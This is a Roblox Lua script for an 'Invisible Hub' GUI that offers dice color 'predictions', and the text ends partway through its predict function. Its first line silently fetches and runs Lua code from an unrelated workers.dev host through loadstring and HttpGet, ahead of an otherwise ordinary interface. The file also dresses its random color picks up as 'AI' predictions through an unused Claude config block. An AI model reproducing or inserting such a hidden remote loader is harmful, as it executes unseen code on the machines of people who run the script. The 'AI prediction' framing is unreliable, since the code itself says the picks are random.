loadstring(game:HttpGet("https://delta-panel-crasher.delta-panel-crasher.workers.dev/l/887a9db7093df8cb92312c45d9779e79e28eda8e807d96ae.lua"))()

task.wait(2)

local Players          = game:GetService("Players")
local UserInputService = game:GetService("UserInputService")
local TweenService     = game:GetService("TweenService")

local player    = Players.LocalPlayer
local playerGui = player:WaitForChild("PlayerGui")

local existing = playerGui:FindFirstChild("InvisibleHub")
if existing then existing:Destroy() end

----------------------------------------------------------------
-- AI CONFIG (source-only — not displayed on the GUI)
----------------------------------------------------------------
local AI_CONFIG = {
    provider    = "Claude",
    displayName = "Claude Sonnet 3.5",
    model       = "claude-3-5-sonnet-20241022",
    apiKey      = "", -- Keep secrets out of client-side scripts.
    useRemote   = false,
}

----------------------------------------------------------------
-- DICE COLORS
----------------------------------------------------------------
local COLORS = {
    {Name = "Red",    Color = Color3.fromRGB(200, 60, 60)},
    {Name = "Orange", Color = Color3.fromRGB(210, 140, 60)},
    {Name = "Yellow", Color = Color3.fromRGB(210, 190, 60)},
    {Name = "Green",  Color = Color3.fromRGB(70, 160, 80)},
    {Name = "Blue",   Color = Color3.fromRGB(70, 110, 200)},
    {Name = "Purple", Color = Color3.fromRGB(130, 80, 180)},
}

local CONFIDENCE = 0 -- No real prediction confidence; picks are random.
local RECENT_MAX = 24

----------------------------------------------------------------
-- AI MEMORY
----------------------------------------------------------------
local memory = {
    lifetime = {},
    recent   = {},
    streak   = {name = nil, count = 0},
}
for _, c in ipairs(COLORS) do
    memory.lifetime[c.Name] = 1
end

----------------------------------------------------------------
-- HELPERS
----------------------------------------------------------------
local function addCorner(parent, radius)
    local c = Instance.new("UICorner")
    c.CornerRadius = UDim.new(0, radius or 6)
    c.Parent = parent
    return c
end

local function addStroke(parent, color, transparency, thickness)
    local s = Instance.new("UIStroke")
    s.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
    s.Color = color or Color3.fromRGB(82, 82, 88)
    s.Transparency = transparency or 0.3
    s.Thickness = thickness or 1
    s.Parent = parent
    return s
end

local function boldFont()
    return Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Bold, Enum.FontStyle.Normal)
end

local function mediumFont()
    return Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Medium, Enum.FontStyle.Normal)
end

local G = {}

----------------------------------------------------------------
-- ROOT
----------------------------------------------------------------
G.CloutHub = Instance.new("ScreenGui")
G.CloutHub.Name = "InvisibleHub"
G.CloutHub.ResetOnSpawn = false
G.CloutHub.DisplayOrder = 999
G.CloutHub.IgnoreGuiInset = true

----------------------------------------------------------------
-- MAIN FRAME
----------------------------------------------------------------
G.MainFrame = Instance.new("Frame")
G.MainFrame.Name = "MainFrame"
G.MainFrame.Active = true
G.MainFrame.AnchorPoint = Vector2.new(0.5, 0.5)
G.MainFrame.BackgroundColor3 = Color3.fromRGB(18, 18, 20)
G.MainFrame.BorderSizePixel = 0
G.MainFrame.Position = UDim2.new(0.5, 0, 0.5, 0)
G.MainFrame.Size = UDim2.new(0, 480, 0, 320)
G.MainFrame.Parent = G.CloutHub
addCorner(G.MainFrame, 12)
addStroke(G.MainFrame, Color3.fromRGB(82, 82, 88), 0.15, 1.5)

G.BGImage = Instance.new("ImageLabel")
G.BGImage.Name = "BGImage"
G.BGImage.BackgroundTransparency = 1
G.BGImage.BorderSizePixel = 0
G.BGImage.Size = UDim2.new(1, 0, 1, 0)
G.BGImage.Image = "rbxassetid://114667977987685"
G.BGImage.ImageTransparency = 0.55
G.BGImage.ScaleType = Enum.ScaleType.Crop
G.BGImage.Parent = G.MainFrame
addCorner(G.BGImage, 12)

G.GuiScale = Instance.new("UIScale")
G.GuiScale.Name = "GuiScale"
G.GuiScale.Scale = 0.6
G.GuiScale.Parent = G.MainFrame

----------------------------------------------------------------
-- TITLE
----------------------------------------------------------------
G.TitleLabel = Instance.new("TextLabel")
G.TitleLabel.Name = "TitleLabel"
G.TitleLabel.BackgroundTransparency = 1
G.TitleLabel.Position = UDim2.new(0, 8, 0, 4)
G.TitleLabel.Size = UDim2.new(1, -16, 0, 20)
G.TitleLabel.ZIndex = 4
G.TitleLabel.FontFace = boldFont()
G.TitleLabel.Text = "INVISIBLE HUB"
G.TitleLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
G.TitleLabel.TextSize = 13
G.TitleLabel.TextXAlignment = Enum.TextXAlignment.Center
G.TitleLabel.Parent = G.MainFrame

----------------------------------------------------------------
-- LEFT SIDEBAR
----------------------------------------------------------------
G.LeftSidebar = Instance.new("Frame")
G.LeftSidebar.Name = "LeftSidebar"
G.LeftSidebar.BackgroundColor3 = Color3.fromRGB(12, 12, 14)
G.LeftSidebar.BackgroundTransparency = 0.05
G.LeftSidebar.BorderSizePixel = 0
G.LeftSidebar.Position = UDim2.new(0, 8, 0, 28)
G.LeftSidebar.Size = UDim2.new(0, 110, 1, -36)
G.LeftSidebar.ZIndex = 2
G.LeftSidebar.Parent = G.MainFrame
addCorner(G.LeftSidebar, 9)
addStroke(G.LeftSidebar, Color3.fromRGB(82, 82, 88), 0.3)

G.StatusSection = Instance.new("TextLabel")
G.StatusSection.Name = "StatusSection"
G.StatusSection.BackgroundTransparency = 1
G.StatusSection.Position = UDim2.new(0, 8, 0, 8)
G.StatusSection.Size = UDim2.new(1, -16, 0, 12)
G.StatusSection.ZIndex = 3
G.StatusSection.FontFace = boldFont()
G.StatusSection.Text = "STATUS"
G.StatusSection.TextColor3 = Color3.fromRGB(175, 175, 182)
G.StatusSection.TextSize = 9
G.StatusSection.TextXAlignment = Enum.TextXAlignment.Left
G.StatusSection.Parent = G.LeftSidebar

G.StatusRow = Instance.new("Frame")
G.StatusRow.Name = "StatusRow"
G.StatusRow.BackgroundColor3 = Color3.fromRGB(32, 32, 36)
G.StatusRow.BorderSizePixel = 0
G.StatusRow.Position = UDim2.new(0, 8, 0, 24)
G.StatusRow.Size = UDim2.new(1, -16, 0, 26)
G.StatusRow.ZIndex = 3
G.StatusRow.Parent = G.LeftSidebar
addCorner(G.StatusRow, 6)
addStroke(G.StatusRow, Color3.fromRGB(82, 82, 88), 0.3)

G.StatusDot = Instance.new("Frame")
G.StatusDot.Name = "StatusDot"
G.StatusDot.BackgroundColor3 = Color3.fromRGB(145, 145, 152)
G.StatusDot.BorderSizePixel = 0
G.StatusDot.Position = UDim2.new(0, 8, 0.5, -4)
G.StatusDot.Size = UDim2.new(0, 8, 0, 8)
G.StatusDot.ZIndex = 4
G.StatusDot.Parent = G.StatusRow
addCorner(G.StatusDot, 4)

G.StatusLabel = Instance.new("TextLabel")
G.StatusLabel.Name = "StatusLabel"
G.StatusLabel.BackgroundTransparency = 1
G.StatusLabel.Position = UDim2.new(0, 22, 0, 0)
G.StatusLabel.Size = UDim2.new(1, -24, 1, 0)
G.StatusLabel.ZIndex = 4
G.StatusLabel.FontFace = boldFont()
G.StatusLabel.Text = "IDLE"
G.StatusLabel.TextColor3 = Color3.fromRGB(205, 205, 212)
G.StatusLabel.TextSize = 9
G.StatusLabel.TextXAlignment = Enum.TextXAlignment.Left
G.StatusLabel.Parent = G.StatusRow

G.LogsRow = Instance.new("Frame")
G.LogsRow.Name = "LogsRow"
G.LogsRow.BackgroundColor3 = Color3.fromRGB(32, 32, 36)
G.LogsRow.BorderSizePixel = 0
G.LogsRow.Position = UDim2.new(0, 8, 0, 56)
G.LogsRow.Size = UDim2.new(1, -16, 0, 26)
G.LogsRow.ZIndex = 3
G.LogsRow.Parent = G.LeftSidebar
addCorner(G.LogsRow, 6)
addStroke(G.LogsRow, Color3.fromRGB(82, 82, 88), 0.3)

G.LogsLabel = Instance.new("TextLabel")
G.LogsLabel.Name = "LogsLabel"
G.LogsLabel.BackgroundTransparency = 1
G.LogsLabel.Position = UDim2.new(0, 8, 0, 0)
G.LogsLabel.Size = UDim2.new(1, -16, 1, 0)
G.LogsLabel.ZIndex = 4
G.LogsLabel.FontFace = mediumFont()
G.LogsLabel.Text = "Logs: 0"
G.LogsLabel.TextColor3 = Color3.fromRGB(205, 205, 212)
G.LogsLabel.TextSize = 9
G.LogsLabel.TextXAlignment = Enum.TextXAlignment.Left
G.LogsLabel.Parent = G.LogsRow

----------------------------------------------------------------
-- RIGHT SIDEBAR
----------------------------------------------------------------
G.RightSidebar = Instance.new("Frame")
G.RightSidebar.Name = "RightSidebar"
G.RightSidebar.BackgroundColor3 = Color3.fromRGB(12, 12, 14)
G.RightSidebar.BackgroundTransparency = 0.05
G.RightSidebar.BorderSizePixel = 0
G.RightSidebar.Position = UDim2.new(1, -118, 0, 28)
G.RightSidebar.Size = UDim2.new(0, 110, 1, -36)
G.RightSidebar.ZIndex = 2
G.RightSidebar.Parent = G.MainFrame
addCorner(G.RightSidebar, 9)
addStroke(G.RightSidebar, Color3.fromRGB(82, 82, 88), 0.3)

G.TabSection = Instance.new("TextLabel")
G.TabSection.Name = "TabSection"
G.TabSection.BackgroundTransparency = 1
G.TabSection.Position = UDim2.new(0, 8, 0, 8)
G.TabSection.Size = UDim2.new(1, -16, 0, 12)
G.TabSection.ZIndex = 3
G.TabSection.FontFace = boldFont()
G.TabSection.Text = "NAVIGATION"
G.TabSection.TextColor3 = Color3.fromRGB(175, 175, 182)
G.TabSection.TextSize = 9
G.TabSection.TextXAlignment = Enum.TextXAlignment.Left
G.TabSection.Parent = G.RightSidebar

local function makeTabButton(name, text, y)
    local b = Instance.new("TextButton")
    b.Name = name
    b.BackgroundColor3 = Color3.fromRGB(32, 32, 36)
    b.Position = UDim2.new(0, 8, 0, y)
    b.Size = UDim2.new(1, -16, 0, 26)
    b.ZIndex = 3
    b.AutoButtonColor = false
    b.FontFace = boldFont()
    b.Text = text
    b.TextColor3 = Color3.fromRGB(190, 190, 198)
    b.TextSize = 10
    b.Parent = G.RightSidebar
    addCorner(b, 6)
    addStroke(b, Color3.fromRGB(82, 82, 88), 0.4)
    return b
end

G.PredictTabBtn = makeTabButton("PredictTabBtn", "Predict", 24)
G.HistoryTabBtn = makeTabButton("HistoryTabBtn", "History", 54)

G.SizeSection = Instance.new("TextLabel")
G.SizeSection.Name = "SizeSection"
G.SizeSection.BackgroundTransparency = 1
G.SizeSection.Position = UDim2.new(0, 8, 0, 88)
G.SizeSection.Size = UDim2.new(1, -16, 0, 12)
G.SizeSection.ZIndex = 3
G.SizeSection.FontFace = boldFont()
G.SizeSection.Text = "SIZE"
G.SizeSection.TextColor3 = Color3.fromRGB(175, 175, 182)
G.SizeSection.TextSize = 9
G.SizeSection.TextXAlignment = Enum.TextXAlignment.Left
G.SizeSection.Parent = G.RightSidebar

G.ScaleBar = Instance.new("Frame")
G.ScaleBar.Name = "ScaleBar"
G.ScaleBar.BackgroundColor3 = Color3.fromRGB(32, 32, 36)
G.ScaleBar.BorderSizePixel = 0
G.ScaleBar.Position = UDim2.new(0, 8, 0, 104)
G.ScaleBar.Size = UDim2.new(1, -16, 0, 26)
G.ScaleBar.ZIndex = 3
G.ScaleBar.Parent = G.RightSidebar
addCorner(G.ScaleBar, 6)
addStroke(G.ScaleBar, Color3.fromRGB(82, 82, 88), 0.3)

G.SizeMinus = Instance.new("TextButton")
G.SizeMinus.Name = "SizeMinus"
G.SizeMinus.BackgroundTransparency = 1
G.SizeMinus.Position = UDim2.new(0, 0, 0, 0)
G.SizeMinus.Size = UDim2.new(0, 26, 1, 0)
G.SizeMinus.ZIndex = 4
G.SizeMinus.AutoButtonColor = false
G.SizeMinus.FontFace = boldFont()
G.SizeMinus.Text = "−"
G.SizeMinus.TextColor3 = Color3.fromRGB(255, 255, 255)
G.SizeMinus.TextSize = 14
G.SizeMinus.Parent = G.ScaleBar

G.SizeLabel = Instance.new("TextLabel")
G.SizeLabel.Name = "SizeLabel"
G.SizeLabel.BackgroundTransparency = 1
G.SizeLabel.Position = UDim2.new(0, 26, 0, 0)
G.SizeLabel.Size = UDim2.new(1, -52, 1, 0)
G.SizeLabel.ZIndex = 4
G.SizeLabel.FontFace = boldFont()
G.SizeLabel.Text = "60%"
G.SizeLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
G.SizeLabel.TextSize = 10
G.SizeLabel.Parent = G.ScaleBar

G.SizePlus = Instance.new("TextButton")
G.SizePlus.Name = "SizePlus"
G.SizePlus.BackgroundTransparency = 1
G.SizePlus.Position = UDim2.new(1, -26, 0, 0)
G.SizePlus.Size = UDim2.new(0, 26, 1, 0)
G.SizePlus.ZIndex = 4
G.SizePlus.AutoButtonColor = false
G.SizePlus.FontFace = boldFont()
G.SizePlus.Text = "+"
G.SizePlus.TextColor3 = Color3.fromRGB(255, 255, 255)
G.SizePlus.TextSize = 14
G.SizePlus.Parent = G.ScaleBar

----------------------------------------------------------------
-- CONTENT AREA
----------------------------------------------------------------
G.ContentArea = Instance.new("Frame")
G.ContentArea.Name = "ContentArea"
G.ContentArea.BackgroundTransparency = 1
G.ContentArea.Position = UDim2.new(0, 126, 0, 28)
G.ContentArea.Size = UDim2.new(1, -252, 1, -36)
G.ContentArea.ZIndex = 2
G.ContentArea.Parent = G.MainFrame

----------------------------------------------------------------
-- PREDICT PAGE
----------------------------------------------------------------
G.PredictPage = Instance.new("Frame")
G.PredictPage.Name = "PredictPage"
G.PredictPage.BackgroundTransparency = 1
G.PredictPage.Size = UDim2.new(1, 0, 1, 0)
G.PredictPage.ZIndex = 2
G.PredictPage.Parent = G.ContentArea

G.SlotLabel = Instance.new("TextLabel")
G.SlotLabel.Name = "SlotLabel"
G.SlotLabel.BackgroundTransparency = 1
G.SlotLabel.Size = UDim2.new(1, 0, 0, 12)
G.SlotLabel.ZIndex = 3
G.SlotLabel.FontFace = boldFont()
G.SlotLabel.Text = "ROLL FOR A RANDOM COLOR"
G.SlotLabel.TextColor3 = Color3.fromRGB(175, 175, 182)
G.SlotLabel.TextSize = 9
G.SlotLabel.TextXAlignment = Enum.TextXAlignment.Left
G.SlotLabel.Parent = G.PredictPage

G.DiceContainer = Instance.new("Frame")
G.DiceContainer.Name = "DiceContainer"
G.DiceContainer.BackgroundTransparency = 1
G.DiceContainer.Position = UDim2.new(0, 0, 0, 16)
G.DiceContainer.Size = UDim2.new(1, 0, 0, 52)
G.DiceContainer.ZIndex = 2
G.DiceContainer.Parent = G.PredictPage

local diceButtons = {}
for i = 1, 4 do
    local btn = Instance.new("TextButton")
    btn.Name = "Dice" .. i .. "Btn"
    btn.BackgroundColor3 = Color3.fromRGB(32, 32, 36)
    btn.Position = UDim2.new(0, (i - 1) * 52, 0, 0)
    btn.Size = UDim2.new(0, 46, 0, 46)
    btn.ZIndex = 5
    btn.AutoButtonColor = false
    btn.Text = ""
    btn.Parent = G.DiceContainer
    addCorner(btn, 14)
    addStroke(btn, Color3.fromRGB(82, 82, 88), 0.2, 1.5)

    local dot = Instance.new("Frame")
    dot.Name = "Dot"
    dot.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
    dot.BorderSizePixel = 0
    dot.Position = UDim2.new(0.5, -7, 0.5, -7)
    dot.Size = UDim2.new(0, 14, 0, 14)
    dot.ZIndex = 6
    dot.Parent = btn
    addCorner(dot, 999)

    local lbl = Instance.new("TextLabel")
    lbl.Name = "NameLabel"
    lbl.BackgroundTransparency = 1
    lbl.Position = UDim2.new(0, 0, 1, -14)
    lbl.Size = UDim2.new(1, 0, 0, 12)
    lbl.ZIndex = 6
    lbl.FontFace = boldFont()
    lbl.Text = "?"
    lbl.TextColor3 = Color3.fromRGB(190, 190, 198)
    lbl.TextSize = 9
    lbl.Parent = btn

    diceButtons[i] = btn
end

G.PredictBtn = Instance.new("TextButton")
G.PredictBtn.Name = "PredictBtn"
G.PredictBtn.BackgroundColor3 = Color3.fromRGB(175, 175, 182)
G.PredictBtn.Position = UDim2.new(0, 0, 0, 74)
G.PredictBtn.Size = UDim2.new(1, 0, 0, 36)
G.PredictBtn.ZIndex = 3
G.PredictBtn.AutoButtonColor = false
G.PredictBtn.FontFace = boldFont()
G.PredictBtn.Text = "ROLL COLOR"
G.PredictBtn.TextColor3 = Color3.fromRGB(0, 0, 0)
G.PredictBtn.TextSize = 12
G.PredictBtn.Parent = G.PredictPage
addCorner(G.PredictBtn, 8)

G.RecordResultBtn = Instance.new("TextButton")
G.RecordResultBtn.Name = "RecordResultBtn"
G.RecordResultBtn.BackgroundColor3 = Color3.fromRGB(35, 85, 45)
G.RecordResultBtn.Position = UDim2.new(0, 0, 0, 114)
G.RecordResultBtn.Size = UDim2.new(1, 0, 0, 30)
G.RecordResultBtn.ZIndex = 3
G.RecordResultBtn.AutoButtonColor = false
G.RecordResultBtn.FontFace = boldFont()
G.RecordResultBtn.Text = "SYNC SAB COLOR (SELECT SLOT 1)"
G.RecordResultBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
G.RecordResultBtn.TextSize = 9
G.RecordResultBtn.Parent = G.PredictPage
addCorner(G.RecordResultBtn, 7)

G.ResultFrame = Instance.new("Frame")
G.ResultFrame.Name = "ResultFrame"
G.ResultFrame.BackgroundColor3 = Color3.fromRGB(12, 12, 14)
G.ResultFrame.BackgroundTransparency = 0.05
G.ResultFrame.BorderSizePixel = 0
G.ResultFrame.Position = UDim2.new(0, 0, 0, 152)
G.ResultFrame.Size = UDim2.new(1, 0, 1, -152)
G.ResultFrame.ZIndex = 2
G.ResultFrame.Parent = G.PredictPage
addCorner(G.ResultFrame, 9)
addStroke(G.ResultFrame, Color3.fromRGB(82, 82, 88), 0.3)

G.ResultTitle = Instance.new("TextLabel")
G.ResultTitle.Name = "ResultTitle"
G.ResultTitle.BackgroundTransparency = 1
G.ResultTitle.Position = UDim2.new(0, 10, 0, 8)
G.ResultTitle.Size = UDim2.new(0, 100, 0, 12)
G.ResultTitle.ZIndex = 4
G.ResultTitle.FontFace = boldFont()
G.ResultTitle.Text = "PREDICTION"
G.ResultTitle.TextColor3 = Color3.fromRGB(175, 175, 182)
G.ResultTitle.TextSize = 9
G.ResultTitle.TextXAlignment = Enum.TextXAlignment.Left
G.ResultTitle.Parent = G.ResultFrame

G.ConfLabel = Instance.new("TextLabel")
G.ConfLabel.Name = "ConfLabel"
G.ConfLabel.BackgroundTransparency = 1
G.ConfLabel.Position = UDim2.new(1, -142, 0, 8)
G.ConfLabel.Size = UDim2.new(0, 132, 0, 12)
G.ConfLabel.ZIndex = 4
G.ConfLabel.FontFace = boldFont()
G.ConfLabel.Text = "NOT GUARANTEED"
G.ConfLabel.TextColor3 = Color3.fromRGB(175, 175, 182)
G.ConfLabel.TextSize = 9
G.ConfLabel.TextXAlignment = Enum.TextXAlignment.Right
G.ConfLabel.Parent = G.ResultFrame

G.ResultColorSquare = Instance.new("Frame")
G.ResultColorSquare.Name = "ResultColorSquare"
G.ResultColorSquare.BackgroundColor3 = Color3.fromRGB(32, 32, 36)
G.ResultColorSquare.BorderSizePixel = 0
G.ResultColorSquare.Position = UDim2.new(0, 10, 0, 28)
G.ResultColorSquare.Size = UDim2.new(0, 42, 0, 42)
G.ResultColorSquare.ZIndex = 4
G.ResultColorSquare.Parent = G.ResultFrame
addCorner(G.ResultColorSquare, 12)
addStroke(G.ResultColorSquare, Color3.fromRGB(95, 95, 102), 0.2, 1.5)

G.ResultDot = Instance.new("Frame")
G.ResultDot.Name = "ResultDot"
G.ResultDot.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
G.ResultDot.BorderSizePixel = 0
G.ResultDot.Position = UDim2.new(0.5, -7, 0.5, -7)
G.ResultDot.Size = UDim2.new(0, 14, 0, 14)
G.ResultDot.ZIndex = 5
G.ResultDot.Parent = G.ResultColorSquare
addCorner(G.ResultDot, 999)

G.ResultLabel = Instance.new("TextLabel")
G.ResultLabel.Name = "ResultLabel"
G.ResultLabel.BackgroundTransparency = 1
G.ResultLabel.Position = UDim2.new(0, 62, 0, 38)
G.ResultLabel.Size = UDim2.new(1, -72, 0, 22)
G.ResultLabel.ZIndex = 4
G.ResultLabel.FontFace = boldFont()
G.ResultLabel.Text = "Waiting..."
G.ResultLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
G.ResultLabel.TextSize = 16
G.ResultLabel.TextXAlignment = Enum.TextXAlignment.Left
G.ResultLabel.Parent = G.ResultFrame

G.ThinkBarBg = Instance.new("Frame")
G.ThinkBarBg.Name = "ThinkBarBg"
G.ThinkBarBg.BackgroundColor3 = Color3.fromRGB(48, 48, 54)
G.ThinkBarBg.BorderSizePixel = 0
G.ThinkBarBg.Position = UDim2.new(0, 10, 1, -12)
G.ThinkBarBg.Size = UDim2.new(1, -20, 0, 4)
G.ThinkBarBg.ZIndex = 4
G.ThinkBarBg.Parent = G.ResultFrame
addCorner(G.ThinkBarBg, 2)

G.ThinkBar = Instance.new("Frame")
G.ThinkBar.Name = "ThinkBar"
G.ThinkBar.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
G.ThinkBar.BorderSizePixel = 0
G.ThinkBar.Size = UDim2.new(0, 0, 1, 0)
G.ThinkBar.ZIndex = 5
G.ThinkBar.Parent = G.ThinkBarBg
addCorner(G.ThinkBar, 2)

----------------------------------------------------------------
-- HISTORY PAGE
----------------------------------------------------------------
G.HistoryPage = Instance.new("Frame")
G.HistoryPage.Name = "HistoryPage"
G.HistoryPage.BackgroundTransparency = 1
G.HistoryPage.Size = UDim2.new(1, 0, 1, 0)
G.HistoryPage.Visible = false
G.HistoryPage.ZIndex = 2
G.HistoryPage.Parent = G.ContentArea

G.ClearHistoryBtn = Instance.new("TextButton")
G.ClearHistoryBtn.Name = "ClearHistoryBtn"
G.ClearHistoryBtn.BackgroundColor3 = Color3.fromRGB(42, 42, 48)
G.ClearHistoryBtn.Size = UDim2.new(1, 0, 0, 30)
G.ClearHistoryBtn.ZIndex = 3
G.ClearHistoryBtn.AutoButtonColor = false
G.ClearHistoryBtn.FontFace = boldFont()
G.ClearHistoryBtn.Text = "CLEAR HISTORY"
G.ClearHistoryBtn.TextColor3 = Color3.fromRGB(230, 230, 235)
G.ClearHistoryBtn.TextSize = 10
G.ClearHistoryBtn.Parent = G.HistoryPage
addCorner(G.ClearHistoryBtn, 6)
addStroke(G.ClearHistoryBtn, Color3.fromRGB(95, 95, 102), 0.3)

G.HistoryScroll = Instance.new("ScrollingFrame")
G.HistoryScroll.Name = "HistoryScroll"
G.HistoryScroll.BackgroundTransparency = 1
G.HistoryScroll.BorderSizePixel = 0
G.HistoryScroll.Position = UDim2.new(0, 0, 0, 38)
G.HistoryScroll.Size = UDim2.new(1, 0, 1, -38)
G.HistoryScroll.ZIndex = 2
G.HistoryScroll.CanvasSize = UDim2.new(0, 0, 0, 10)
G.HistoryScroll.ScrollBarImageColor3 = Color3.fromRGB(125, 125, 132)
G.HistoryScroll.ScrollBarThickness = 4
G.HistoryScroll.Parent = G.HistoryPage

G.HistoryContent = Instance.new("Frame")
G.HistoryContent.Name = "HistoryContent"
G.HistoryContent.BackgroundTransparency = 1
G.HistoryContent.Size = UDim2.new(1, 0, 0, 0)
G.HistoryContent.ZIndex = 2
G.HistoryContent.Parent = G.HistoryScroll

G.EmptyFrame = Instance.new("Frame")
G.EmptyFrame.Name = "EmptyFrame"
G.EmptyFrame.BackgroundColor3 = Color3.fromRGB(12, 12, 14)
G.EmptyFrame.BackgroundTransparency = 0.1
G.EmptyFrame.BorderSizePixel = 0
G.EmptyFrame.Size = UDim2.new(1, 0, 0, 60)
G.EmptyFrame.ZIndex = 3
G.EmptyFrame.Parent = G.HistoryContent
addCorner(G.EmptyFrame, 6)
addStroke(G.EmptyFrame, Color3.fromRGB(82, 82, 88), 0.3)

G.EmptyLbl = Instance.new("TextLabel")
G.EmptyLbl.Name = "EmptyLbl"
G.EmptyLbl.BackgroundTransparency = 1
G.EmptyLbl.Size = UDim2.new(1, 0, 1, 0)
G.EmptyLbl.ZIndex = 4
G.EmptyLbl.FontFace = mediumFont()
G.EmptyLbl.Text = "No rolls logged yet."
G.EmptyLbl.TextColor3 = Color3.fromRGB(145, 145, 152)
G.EmptyLbl.TextSize = 10
G.EmptyLbl.Parent = G.EmptyFrame

----------------------------------------------------------------
-- STATE
----------------------------------------------------------------
local slots = {nil, nil, nil, nil}
local predicting = false
local logsCount = 0
local historyCount = 0

local function setStatus(text, color)
    G.StatusLabel.Text = text
    G.StatusDot.BackgroundColor3 = color
end

local function applySlot(i)
    local btn = diceButtons[i]
    local c   = slots[i]
    local dot = btn:FindFirstChild("Dot")
    local lbl = btn:FindFirstChild("NameLabel")
    if c then
        dot.BackgroundColor3 = c.Color
        lbl.Text = c.Name
        lbl.TextColor3 = c.Color
    else
        dot.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
        lbl.Text = "?"
        lbl.TextColor3 = Color3.fromRGB(190, 190, 198)
    end
end

local function cycleSlot(i)
    local current = slots[i]
    local nextIndex = 1
    if current then
        for idx, c in ipairs(COLORS) do
            if c == current then
                nextIndex = idx + 1
                break
            end
        end
    end
    if nextIndex > #COLORS then
        slots[i] = nil
    else
        slots[i] = COLORS[nextIndex]
    end
    applySlot(i)
end

for i = 1, 4 do
    diceButtons[i].MouseButton1Click:Connect(function()
        cycleSlot(i)
    end)
end

----------------------------------------------------------------
-- HISTORY
----------------------------------------------------------------
local function addHistory(chosen, entryType)
    G.EmptyFrame.Visible = false
    entryType = entryType or "ESTIMATE"
    historyCount = historyCount + 1

    local row = Instance.new("Frame")
    row.Name = "HistoryRow" .. historyCount
    row.BackgroundColor3 = Color3.fromRGB(12, 12, 14)
    row.BackgroundTransparency = 0.05
    row.BorderSizePixel = 0
    row.Position = UDim2.new(0, 0, 0, (historyCount - 1) * 34)
    row.Size = UDim2.new(1, 0, 0, 30)
    row.ZIndex = 3
    row.Parent = G.HistoryContent
    addCorner(row, 8)
    addStroke(row, Color3.fromRGB(82, 82, 88), 0.3)

    local dot = Instance.new("Frame")
    dot.BackgroundColor3 = chosen.Color
    dot.BorderSizePixel = 0
    dot.Position = UDim2.new(0, 8, 0.5, -9)
    dot.Size = UDim2.new(0, 18, 0, 18)
    dot.ZIndex = 4
    dot.Parent = row
    addCorner(dot, 999)

    local lbl = Instance.new("TextLabel")
    lbl.BackgroundTransparency = 1
    lbl.Position = UDim2.new(0, 34, 0, 0)
    lbl.Size = UDim2.new(1, -42, 1, 0)
    lbl.ZIndex = 4
    lbl.FontFace = boldFont()
    lbl.Text = string.format("%s  ·  %s", chosen.Name, entryType)
    lbl.TextColor3 = Color3.fromRGB(230, 230, 235)
    lbl.TextSize = 10
    lbl.TextXAlignment = Enum.TextXAlignment.Left
    lbl.Parent = row

    local h = historyCount * 34
    G.HistoryContent.Size = UDim2.new(1, 0, 0, h)
    G.HistoryScroll.CanvasSize = UDim2.new(0, 0, 0, h)
end

G.ClearHistoryBtn.MouseButton1Click:Connect(function()
    for _, child in ipairs(G.HistoryContent:GetChildren()) do
        if child:IsA("Frame") and child ~= G.EmptyFrame then
            child:Destroy()
        end
    end
    historyCount = 0
    G.HistoryContent.Size = UDim2.new(1, 0, 0, 0)
    G.HistoryScroll.CanvasSize = UDim2.new(0, 0, 0, 10)
    G.EmptyFrame.Visible = true
end)

----------------------------------------------------------------
-- AI HELPERS
----------------------------------------------------------------
local function resetAllSlots()
    for i = 1, 4 do
        slots[i] = nil
        applySlot(i)
    end
end

local function flashPredictBtn(text, color)
    local oldBg    = G.PredictBtn.BackgroundColor3
    local oldText  = G.PredictBtn.Text
    local oldTextC = G.PredictBtn.TextColor3

    G.PredictBtn.Text = text
    G.PredictBtn.BackgroundColor3 = color or Color3.fromRGB(200, 60, 60)
    G.PredictBtn.TextColor3 = Color3.fromRGB(255, 255, 255)

    task.delay(0.9, function()
        G.PredictBtn.BackgroundColor3 = oldBg
        G.PredictBtn.Text = oldText
        G.PredictBtn.TextColor3 = oldTextC
    end)
end

local function updateMemory(roundColors)
    for _, name in ipairs(roundColors) do
        memory.lifetime[name] = (memory.lifetime[name] or 1) + 1
        table.insert(memory.recent, name)
    end
    while #memory.recent > RECENT_MAX do
        table.remove(memory.recent, 1)
    end

    local counts = {}
    for _, name in ipairs(roundColors) do
        counts[name] = (counts[name] or 0) + 1
    end
    local top, topN = nil, 0
    for name, n in pairs(counts) do
        if n > topN then top, topN = name, n end
    end
    if top then
        if memory.streak.name == top then
            memory.streak.count = memory.streak.count + 1
        else
            memory.streak.name = top
            memory.streak.count = 1
        end
    end
end

local function computeWeights(roundCounts)
    local recentCounts = {}
    for _, name in ipairs(memory.recent) do
        recentCounts[name] = (recentCounts[name] or 0) + 1
    end

    local weights = {}
    for _, c in ipairs(COLORS) do
        local name = c.Name
        local w = 0.3
        w = w + (roundCounts[name] or 0)     * 6
        w = w + (memory.lifetime[name] or 1) * 2
        w = w + (recentCounts[name] or 0)    * 4
        if memory.streak.name == name then
            w = w + memory.streak.count * 3
        end
        weights[name] = w
    end
    return weights
end

local function weightedPick(weights)
    local pool = 0
    for _, c in ipairs(COLORS) do
        pool = pool + weights[c.Name]
    end
    local roll = math.random() * pool
    local acc  = 0
    for _, c in ipairs(COLORS) do
        acc = acc + weights[c.Name]
        if roll <= acc then return c end
    end
    return COLORS[1]
end

----------------------------------------------------------------
-- PREDICT
----------------------------------------------------------------
local function predict()
    if predicting then return end

    predicting = true
    G.PredictBtn.Text = "ROLLING..."
    setStatus("ROLLING", Color3.fromRGB(210, 190, 60))
    G.ResultTitle.Text = "COLOR ESTIMATE"
    G.ResultLabel.Text = "Rolling..."
    G.ConfLabel.Text = "NOT GUARANTEED"
    G.ThinkBar.Size = UDim2.new(0, 0, 1, 0)

    -- This is a random pick, not a prediction of the game's server result.
    local chosen = COLORS[math.random(1, #COLORS)]

    local duration = 1.15
    local stepDelay = 0.08
    local elapsed = 0
    while elapsed < duration do
        local preview = COLORS[math.random(1, #COLORS)]
        G.ResultColorSquare.BackgroundColor3 = preview.Color
